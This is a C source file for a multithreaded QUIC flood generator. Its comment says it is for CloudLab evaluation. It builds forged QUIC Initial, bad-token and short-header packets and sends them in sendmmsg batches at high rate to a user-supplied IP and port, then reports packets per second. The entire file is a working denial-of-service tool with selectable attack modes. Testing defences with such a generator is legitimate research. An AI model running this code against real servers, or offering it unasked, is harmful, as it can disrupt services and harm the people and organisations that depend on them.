// SPDX-License-Identifier: GPL-2.0
/* High-rate sendmmsg QUIC flood generator for CloudLab evaluation. */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define BATCH 128

enum atk_mode { ATK_INITIAL = 0, ATK_BAD_TOKEN = 1, ATK_SHORT = 2 };

struct worker_arg {
    struct sockaddr_in dst;
    enum atk_mode mode;
    int dur_sec;
    uint64_t pkts_sent;
    uint32_t seed;
};

static uint32_t xorshift32(uint32_t *s)
{
    uint32_t x = *s;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    *s = x;
    return x;
}

static void *worker_fn(void *arg)
{
    struct worker_arg *w = arg;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0)
        return NULL;
    int sndbuf = 4 * 1024 * 1024;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    if (connect(fd, (const struct sockaddr *)&w->dst, sizeof(w->dst)) < 0) {
        close(fd);
        return NULL;
    }

    size_t pkt_len = (w->mode == ATK_SHORT) ? 64 : 1200;
    uint8_t bufs[BATCH][1200];
    struct iovec iov[BATCH];
    struct mmsghdr msgs[BATCH];
    memset(bufs, 0, sizeof(bufs));
    memset(msgs, 0, sizeof(msgs));

    for (int i = 0; i < BATCH; i++) {
        uint8_t *p = bufs[i];
        if (w->mode == ATK_SHORT) {
            p[0] = 0x40;
            uint32_t r = xorshift32(&w->seed);
            memcpy(p + 1, &r, 4);
        } else {
            p[0] = 0xc0;
            p[4] = 0x01; /* QUIC v1 */
            p[5] = 8;    /* DCID len */
            uint32_t r = xorshift32(&w->seed);
            memcpy(p + 6, &r, 4);
            p[14] = 4;   /* SCID len */
            if (w->mode == ATK_BAD_TOKEN) {
                p[19] = 37; /* Invalid 37B token */
                p[20] = 0xde;
                p[21] = 0xad;
            } else {
                p[19] = 0; /* Token len = 0 */
            }
        }
        iov[i].iov_base = bufs[i];
        iov[i].iov_len = pkt_len;
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    struct timespec t0, now;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        for (int i = 0; i < BATCH; i++) {
            uint32_t r = xorshift32(&w->seed);
            memcpy(bufs[i] + (w->mode == ATK_SHORT ? 5 : 10), &r, 4);
        }
        int n = sendmmsg(fd, msgs, BATCH, 0);
        if (n > 0)
            w->pkts_sent += (uint64_t)n;
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (now.tv_sec - t0.tv_sec >= w->dur_sec)
            break;
    }

    close(fd);
    return NULL;
}

int main(int argc, char **argv)
{
    if (argc < 5) {
        fprintf(stderr, "Usage: %s <dst_ip> <port> <initial|bad-token|short> <dur_sec> [threads]\n",
                argv[0]);
        return 1;
    }

    enum atk_mode mode = ATK_INITIAL;
    if (strcmp(argv[3], "bad-token") == 0)
        mode = ATK_BAD_TOKEN;
    else if (strcmp(argv[3], "short") == 0)
        mode = ATK_SHORT;

    int dur = atoi(argv[4]);
    int nthr = argc >= 6 ? atoi(argv[5]) : 4;
    if (nthr < 1) nthr = 1;
    if (nthr > 64) nthr = 64;

    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)atoi(argv[2])),
    };
    inet_pton(AF_INET, argv[1], &dst.sin_addr);

    pthread_t th[64];
    struct worker_arg args[64];
    for (int i = 0; i < nthr; i++) {
        args[i].dst = dst;
        args[i].mode = mode;
        args[i].dur_sec = dur;
        args[i].pkts_sent = 0;
        args[i].seed = 0x12345678U ^ ((uint32_t)i * 0x9e3779b9U);
        pthread_create(&th[i], NULL, worker_fn, &args[i]);
    }

    uint64_t tot = 0;
    for (int i = 0; i < nthr; i++) {
        pthread_join(th[i], NULL);
        tot += args[i].pkts_sent;
    }
    printf("pkts=%llu pps=%.0f\n", (unsigned long long)tot, dur > 0 ? (double)tot / dur : 0.0);
    return 0;
}
